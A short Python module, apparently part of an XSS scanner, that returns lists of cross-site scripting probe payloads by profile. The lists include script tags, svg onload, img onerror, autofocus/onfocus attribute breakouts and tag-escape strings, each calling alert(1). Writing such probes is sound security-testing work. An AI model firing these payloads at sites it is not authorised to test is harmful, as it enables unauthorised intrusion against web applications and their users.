from __future__ import annotations


def get_payloads(profile: str) -> list[str]:
    key = (profile or "modern").strip().lower()
    if key in {"basic", "default"}:
        return [
            "<script>alert(1)</script>",
            "<svg/onload=alert(1)>",
            "\"><svg/onload=alert(1)>",
            "'><img src=x onerror=alert(1)>",
        ]
    if key in {"modern", "full"}:
        return [
            "<script>alert(1)</script>",
            "<svg/onload=alert(1)>",
            "\"><svg/onload=alert(1)>",
            "</script><svg/onload=alert(1)>",
            "</textarea><svg/onload=alert(1)>",
            "'><img src=x onerror=alert(1)>",
            "\"><img src=x onerror=alert(1)>",
            "\" autofocus onfocus=alert(1) x=\"",
            "' autofocus onfocus=alert(1) x='",
            "\"><details open ontoggle=alert(1)>",
        ]
    return get_payloads("modern")
